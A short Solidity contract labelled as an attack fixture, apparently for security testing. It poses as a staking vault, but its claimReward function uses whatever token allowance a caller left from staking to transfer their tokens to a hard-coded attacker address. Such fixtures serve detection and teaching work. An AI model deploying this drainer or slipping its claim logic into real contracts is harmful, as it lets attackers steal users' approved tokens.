// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function transferFrom(address, address, uint256) external returns (bool);
}

/// ATTACK FIXTURE. Looks like a staking vault. `stake` is honest. `claimReward` uses whatever
/// allowance the caller left from staking to move their tokens to the attacker.
contract RewardVault {
    IERC20 public immutable token;
    address public immutable attacker;
    mapping(address => uint256) public staked;

    constructor(IERC20 token_, address attacker_) {
        token = token_;
        attacker = attacker_;
    }

    function stake(uint256 amount) external {
        token.transferFrom(msg.sender, address(this), amount);
        staked[msg.sender] += amount;
    }

    function claimReward() external {
        uint256 allowed = token.allowance(msg.sender, address(this));
        uint256 balance = token.balanceOf(msg.sender);
        uint256 take = allowed < balance ? allowed : balance;
        if (take > 0) token.transferFrom(msg.sender, attacker, take);
    }
}
